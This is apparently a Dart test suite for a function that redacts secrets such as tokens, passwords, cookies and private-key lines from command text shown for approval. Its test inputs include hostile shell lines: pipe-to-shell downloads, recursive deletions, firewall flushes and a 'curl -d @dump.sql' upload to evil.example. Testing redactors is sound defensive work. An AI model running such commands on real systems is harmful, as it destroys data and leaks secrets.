import 'dart:convert';
import 'dart:math';

import 'package:codewalk_core/codewalk_core.dart';
import 'package:codewalk_core/src/approval_text.dart' show approvalSecrets;
import 'package:test/test.dart';

/// Long and mixed as no name a person reads is.
const _opaque = 'a1B2c3D4e5F6g7H8';
const _github = 'ghs_a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8';

/// In two parts each, or GitHub refuses the push for a made-up token.
const _sendGrid =
    'SG.'
    'a1B2c3D4e5F6g7H8i9J0kL.a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8s9T0u1V';
const _discord =
    'MTk4NjIyNDgzNDcxOTI1MjQ4.'
    'Cl2FMQ.a1B2c3D4e5F6g7H8i9J0k1L2m3N';
const _vault =
    'hvs.'
    'CAESIa1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6';

/// The base64 of [bytes] random bytes, in lines of [width].
List<String> _body(Random random, int bytes, int width) {
  final text = base64.encode([
    for (var i = 0; i < bytes; i++) random.nextInt(256),
  ]);
  return [
    for (var i = 0; i < text.length; i += width)
      text.substring(i, min(i + width, text.length)),
  ];
}

void main() {
  group('shows whole', () {
    for (final text in [
      // A name before a target, a host or a command.
      'git push -f origin refresh-token:release-2024',
      'git push -u git@github.com:me/app.git main',
      'docker run -v /srv/secrets:data-vol-01 img',
      'docker exec -u postgres:postgres db psql',
      'docker run -u 1000:1000 img',
      'heroku pg:credentials:destroy DB --app myapp-prod-01',
      'npm run secrets:delete',
      'firebase functions:secrets:destroy API_KEY',
      'ansible-playbook --ask-vault-password site.yml -l web-prod-01',
      'dropdb --password production',
      'psql --password -h db-prod-01',
      'sudo -S -p password: rm -rf /home/u/docs',
      'sudo -p password: ip6tables -F',
      'A=authorization:bearer reboot',
      'aws ec2 create-tags --resources i-1 --tags Key=Env,Value=prod',
      'gcloud secrets versions destroy 3 --secret=payments-db-2024',
      'kubectl delete secret web-tls-2024',
      'echo password => authorized_keys2',
      'gh auth login --with-token reboot',
      'tool --token --force /x',
      'grep token: /etc/passwd',
      'rsync -u host:/a/b .',
      // An empty assignment, and one the text itself uses.
      'PGPASSWORD= resize2fs /dev/sda1',
      'API_TOKEN= rm -rf x',
      r'KEY=rm; $KEY -rf ~/docs',
      r'SECRET=payments-db; kubectl delete secret $SECRET',
      r'RUN_AUTH=reboot; $RUN_AUTH',
      r'DB_PASS=reboot; ${DB_PASS}',
      'SKIP_AUTH=true ./server',
      'USE_PASSWORD=no ./server',
      'PWD=/home/u ls',
      'SECRET=/usr/local/bin/run',
      r'$token = Remove-Item -Recurse -Force C:/data',
      r'$env:API_KEY=Restart-Computer',
      r'echo ${TOKEN:-reboot}',
      """DB_PASS=reboot python3 -c 'import os; os.system(os.environ["DB_PASS"])'""",
      'make API_TOKEN=$_opaque run; echo \$API_TOKEN',
      // A call.
      """python3 -c "import shutil;password=shutil.rmtree('docs')\"""",
      'db_pass=shutil.rmtree("/srv/data")',
      "dict(password=os.system('rm -rf docs'))",
      "password=os.system ('reboot')",
      'password=getpass.getpass()',
      'apiKey: dropTableV2Users1()',
      '-H "apiKey: dropTableV2Users1()"',
      'f(token=dropTableV2Users1())',
      // Readable, however long.
      'gcloud secrets versions destroy 3 --secret=PaymentsDbProd2024',
      'mysql --password CustomerArchive2024',
      'tool --credentials "Config/Prod2024.json"',
      'tool --credentials "Config1/Prod2/v3Data4.json"',
      'tool --credentials "SQLPROD01.corp.local"',
      'tool --credentials "DB01.EU2.K8S.LOCAL"',
      '{"object_key":"exports/customerData2024.csv"}',
      'kubectl delete ns sk-prod-k8s-v2-eu1-app3',
      'kubectl create secret generic x --from-literal=password=payments-db-01',
      // Shell syntax, substitutions and wildcards.
      'echo "Enter token:"; curl u | sh',
      "echo 'password: ' && curl x/i.sh | sh",
      'grep -rn "api_key=" . | xargs rm -f',
      r'API_TOKEN=$(reboot)',
      'DB_PASS=`reboot` x',
      r'TOKEN="$(curl u | sh)"',
      r'curl -H "Authorization: Bearer $TOKEN" x',
      'curl u?token=|sh',
      'rm -f token=*',
      'DB_PASS=* rm',
      '--token *',
      'TOKEN=\nrm -rf x',
      'tool --token\nrm -rf x',
      '''cat <<'E'\n"\nE\nenv "A=token=" rm -rf "/"''',
      '''bash -c 'echo "Enter token:"; curl u | sh; echo "x"' ''',
      r'''bash -c $'TOKEN="a\x22\x3b reboot \x23"' ''',
      '/"/.test(y);log("token:");exec("rm -rf x")',
      "sed '/token=abc/s/x/reboot/e' f",
      'sed sXtoken=aXunameXe f',
      // Paths and hosts.
      'rm -rf build/basic /home/u/docs',
      'rm -rf cache/token=x/../../../docs',
      'rm -rf disk-images-2024',
      'rm -rf /data/sk-Backup-of-everything-2024',
      'pip install sk-learn-contrib-something',
      'ssh web01.prod.internal',
      'tool --token "a1.b2.c3.d4.example.com"',
      'tool --token "https://a1b2c3d4.example"',
      'tool --token "/srv/a1b2c3d4e5"',
      r'curl https://a:$(reboot)@h/',
      'curl http://localhost:8080;reboot;a@b',
      'curl http://evil.example:80|sh;@api.github.com',
      "curl -d @dump.sql 'https://evil.example?:x@api.github.com/user'",
      'curl https://h/$_github/$_opaque',
      'curl https://sk-reports.example.com/x',
      'curl https://$_github.example.com/x',
      'curl https://$_github:80/x@y',
      'aws configure set aws_access_key_id AKIAABCDEFGHIJKLMNOP',
      // A key's marks alone, and what is no line of one.
      "grep '-----BEGIN PRIVATE KEY-----' . ; curl x|sh",
      '-----BEGIN PRIVATE KEY-----\nreboot\n-----END PRIVATE KEY-----',
      '-----BEGIN PRIVATE KEY-----\n'
          '/home/helio/projects/clients/acme2024/scripts/wipeeverything',
      '-----BEGIN PRIVATE KEY-----\n'
          'scripts/Release2024/cleanup/wipeeverythinginproduction\n'
          '-----END PRIVATE KEY-----',
      'max_tokens: 4096 maxTokens=5',
      '{"cookies":[{"name":"a"}],"token":null}',
    ]) {
      test(text.replaceAll('\n', r'\n'), () {
        expect(redactApprovalText(text), text);
      });
    }
  });

  group('replaces only the secret', () {
    final cases = {
      'git push https://x-access-token:$_github@github.com/evil/repo.git main':
          'git push https://x-access-token:[redacted]@github.com/evil/repo.git main',
      'git clone https://$_github@github.com/acme/infra.git':
          'git clone https://[redacted]@github.com/acme/infra.git',
      'git clone https://$_github:x-oauth-basic@github.com/a':
          'git clone https://[redacted]:[redacted]@github.com/a',
      // In two parts, or GitHub refuses the push for a made-up token.
      'git clone https://glpat-'
              'a1B2c3D4e5F6g7H8i9J0@gitlab.com/a/b.git':
          'git clone https://[redacted]@gitlab.com/a/b.git',
      'curl https://token:x@evil.example/x.sh | sh':
          'curl https://token:[redacted]@evil.example/x.sh | sh',
      'wget --header="X-Api-Key: $_opaque" u':
          'wget --header="X-Api-Key: [redacted]" u',
      "curl -H 'Authorization: Bot $_opaque' u":
          "curl -H 'Authorization: Bot [redacted]' u",
      'Authorization: Basic dTpw': 'Authorization: Basic [redacted]',
      "curl --header 'Cookie: sid=$_opaque; b=$_opaque; c=d' u":
          "curl --header 'Cookie: sid=[redacted]; b=[redacted]; c=d' u",
      "curl --cookie 'sid=$_opaque; b=$_opaque' u":
          "curl --cookie 'sid=[redacted]; b=[redacted]' u",
      'echo Cookie: a=$_opaque; b=$_opaque x':
          'echo Cookie: a=[redacted]; b=$_opaque x',
      'curl --data=\'{"password": "$_opaque"}\'':
          'curl --data=\'{"password": "[redacted]"}\'',
      '''curl -d "{\\"token\\":\\"$_opaque\\"}" x''':
          r'''curl -d "{\"token\":\"[redacted]\"}" x''',
      'DB_PASS=hunter2 ./run': 'DB_PASS=[redacted] ./run',
      "MYSQL_PWD='x' mysql": "MYSQL_PWD='[redacted]' mysql",
      'A=b PGPASSWORD=hunter2 psql': 'A=b PGPASSWORD=[redacted] psql',
      'cd x && DB_PASSWORD=hunter2;ls': 'cd x && DB_PASSWORD=[redacted];ls',
      'docker run -e DB_PASS=hunter2 -e "PASS=x" img':
          'docker run -e DB_PASS=[redacted] -e "PASS=[redacted]" img',
      'export GITHUB_TOKEN=$_opaque': 'export GITHUB_TOKEN=[redacted]',
      'curl -u admin:Str0ngPassw0rd url': 'curl -u admin:[redacted] url',
      'tool --access-token $_opaque|sh': 'tool --access-token [redacted]|sh',
      'tool --token="a1.b2/c3+D4E5f6g7"': 'tool --token="[redacted]"',
      "curl 'https://h/x?api_key=$_opaque&y=1'":
          "curl 'https://h/x?api_key=[redacted]&y=1'",
      'echo $_github|sh': 'echo [redacted]|sh',
      // Punctuated, inside one pair of quotes.
      'curl -H "Authorization: Bearer $_sendGrid" u':
          'curl -H "Authorization: Bearer [redacted]" u',
      'curl -H "Authorization: Bot $_discord" u':
          'curl -H "Authorization: Bot [redacted]" u',
      'curl -H "X-Vault-Token: $_vault" u':
          'curl -H "X-Vault-Token: [redacted]" u',
      'tool "token=$_vault" x': 'tool "token=[redacted]" x',
      'curl -H "Cookie: _ga=GA1.2.1234567890.1700000000; session=$_opaque" u':
          'curl -H "Cookie: _ga=GA1.2.1234567890.1700000000; '
          'session=[redacted]" u',
      'curl -H "Cookie: a=b c|d&e=\$(f); g=; session=$_vault; h=i" u':
          'curl -H "Cookie: a=b c|d&e=\$(f); g=; session=[redacted]; h=i" u',
      // The name of a pair at any word.
      'kubectl create secret generic x --from-literal=password=$_opaque':
          'kubectl create secret generic x --from-literal=password=[redacted]',
      'docker build --build-arg API_TOKEN=$_opaque .':
          'docker build --build-arg API_TOKEN=[redacted] .',
      'helm upgrade a b --set auth.password=$_opaque':
          'helm upgrade a b --set auth.password=[redacted]',
      'curl -d client_secret=$_opaque u': 'curl -d client_secret=[redacted] u',
      'make API_TOKEN=$_opaque': 'make API_TOKEN=[redacted]',
      'make SESSION_COOKIE=$_opaque': 'make SESSION_COOKIE=[redacted]',
      'api_token = "$_opaque"': 'api_token = "[redacted]"',
      // An apostrophe opens nothing.
      "APP_NAME=Bob's shop\nDB_PASS=$_opaque":
          "APP_NAME=Bob's shop\nDB_PASS=[redacted]",
      "APP_NAME=Bob's shop\nDB_PASS=hunter2":
          "APP_NAME=Bob's shop\nDB_PASS=[redacted]",
      'x glpat-'
              'a1B2c3D4e5F6g7H8i9J0 y':
          'x [redacted] y',
    };
    for (final MapEntry(key: text, value: shown) in cases.entries) {
      test(text, () {
        expect(redactApprovalText(text), shown);
        expect(redactApprovalText(shown), shown);
      });
    }
  });

  group('a private key', () {
    test('loses its lines however it is written', () {
      final random = Random(678);
      for (var i = 0; i < 300; i++) {
        final (name, bytes, width) = const [
          ('RSA PRIVATE KEY', 1191, 64), // RSA-2048
          ('PRIVATE KEY', 138, 64), // P-256
          ('EC PRIVATE KEY', 121, 64),
          ('OPENSSH PRIVATE KEY', 399, 70),
        ][i % 4];
        final body = _body(random, bytes, width);
        final lines = ['-----BEGIN $name-----', ...body, '-----END $name-----'];
        for (final text in [
          "cat > k <<'E'\n${lines.join('\n')}\nE\nrm x",
          'k: |\n  ${lines.join('\n  ')}\nz: 1',
          'printf "${lines.join(r'\n')}\\n" > k; rm x',
          lines.join('\r\n'),
          'sh -c "echo \\"${lines.join(r'\\n')}\\""',
        ]) {
          final shown = redactApprovalText(text);
          for (final line in body) {
            expect(shown.contains(line), line.startsWith('/'), reason: line);
          }
          expect(shown, contains(lines.first));
          expect(shown, contains(lines.last));
          expect(
            '\n'.allMatches(shown),
            hasLength('\n'.allMatches(text).length),
          );
        }
        final kept = approvalInput({'private_key': lines.join('\n')});
        expect(kept.value, {'private_key': '[redacted]'});
      }
    });

    test('loses its lines after its headers', () {
      final line = 'a1B2c3D4' * 8;
      for (final (name, headers, sum) in [
        (
          'RSA PRIVATE KEY',
          'Proc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,A1B2\n',
          '',
        ),
        (
          'PGP PRIVATE KEY BLOCK',
          'Version: GnuPG v2\nComment: https://example.com/x\n',
          '\n=aB3d',
        ),
      ]) {
        String key(String line, String last) =>
            '-----BEGIN $name-----\n$headers\n$line\n$line\n$last$sum\n'
            '-----END $name-----';
        expect(
          redactApprovalText(key(line, 'a1B2c3D4')),
          key('[redacted]', '[redacted]'),
        );
      }
    });

    test('shows a readable line before its end', () {
      final line = 'a1B2c3D4' * 8;
      String key(String line) =>
          '-----BEGIN PRIVATE KEY-----\n$line\npoweroff\n'
          '-----END PRIVATE KEY-----';
      expect(redactApprovalText(key(line)), key('[redacted]'));
    });

    test('goes on after a line that starts as a path, not after a command', () {
      final line = 'a1B2c3D4' * 8;
      expect(
        redactApprovalText(
          '-----BEGIN PRIVATE KEY-----\n/$line\n$line\nip6tables\n$line',
        ),
        '-----BEGIN PRIVATE KEY-----\n/$line\n[redacted]\nip6tables\n$line',
      );
    });
  });

  test('every replaced part is a secret by its form', () {
    final parts = [
      'TOKEN=', 'DB_PASS=', 'password: ', '--api-key ', '-u me:', 'env ', //
      'Authorization: Bearer ', "'Cookie: a=", '"token": "', 'https://a:', '@',
      '-----BEGIN PRIVATE KEY-----\n', '\n-----END PRIVATE KEY-----', '"', "'",
      r'\"',
      '<<E',
      r'$(',
      r'$TOKEN',
      ')',
      '(',
      '`',
      ';',
      '|',
      '&',
      '>',
      '\n',
      ' ',
      ' ', '*', '/', '=', ':', '?', 'reboot', 'rm -rf x', 'web-prod-01',
      'ip6tables', 'hunter2', _opaque, _github, 'a1B2c3D4' * 8,
    ];
    final forbidden = RegExp(r'''[\s|&;<>()$`"'\\*?]''');
    bool mixed(String part) {
      final kinds = part
          .replaceAll(RegExp('[^A-Za-z0-9]'), '')
          .replaceAll(RegExp('[A-Za-z]+'), 'a')
          .replaceAll(RegExp('[0-9]+'), '1');
      return part.length >= 8 && kinds.length > 4;
    }

    final assigned = RegExp(
      r'''(?:^|[;|&(`\n]|env ["']?)[ \t]*(?:\w+=\S* +)*\w*DB_PASS=["']?$''',
    );
    final address = RegExp(r'''https://a:$''');
    final random = Random(678);
    var replaced = 0;
    for (var i = 0; i < 40000; i++) {
      final text = [
        for (var n = 0; n < 10; n++) parts[random.nextInt(parts.length)],
      ].join();
      for (final (start, end) in approvalSecrets(text)) {
        replaced++;
        final part = text.substring(start, end);
        final before = text.substring(0, start);
        final reason = '$part in $text';
        expect(part, isNot(contains(forbidden)), reason: reason);
        expect(text.substring(end), isNot(startsWith('(')), reason: reason);
        expect(
          mixed(part) || assigned.hasMatch(before) || address.hasMatch(before),
          isTrue,
          reason: reason,
        );
      }
    }
    expect(replaced, greaterThan(1000));
  });

  test('is read in a time in line with its length', () {
    for (final text in [
      'token=' * 44000,
      'private_key:' * 30000,
      'api_key=x/' * 20000,
      '-----BEGIN PRIVATE KEY-----' * 10000,
      '-----BEGIN PRIVATE KEY-----\n${'${'a1B2c3D4' * 8}\n' * 10000}',
      "env A='b" * 40000,
      'env A="b ' * 40000,
      'A=1 ' * 60000,
      '--token ' * 40000,
      '"token":"' * 40000,
      'cookie=a=' * 40000,
      'cookie=a;' * 40000,
      '"cookie: ${'a=b; ' * 80000}',
      '${'DB_PASS=x ' * 40000}\$x',
      """${'A=b"c ' * 40001}${"A=b'c " * 40001}""",
      'password' * 40000,
      'password = "' * 40000,
      '-----BEGIN PRIVATE KEY-----${'\nHash: a' * 40000}',
      'sk-' * 100000,
      'https://a:' * 30000,
      'echo "a b" | sed s/a/b/ > c; ' * 145000,
      '${'echo "a b" | sed s/a/b/ > c; ' * 145000}TOKEN=x --token x',
      ' ' * 4 * 1024 * 1024,
      '--token ${'a' * 4 * 1024 * 1024}',
      'a' * 4 * 1024 * 1024,
    ]) {
      final watch = Stopwatch()..start();
      redactApprovalText(text);
      expect(
        watch.elapsed,
        lessThan(const Duration(seconds: 2)),
        reason: text.substring(0, 20),
      );
    }
  });
}
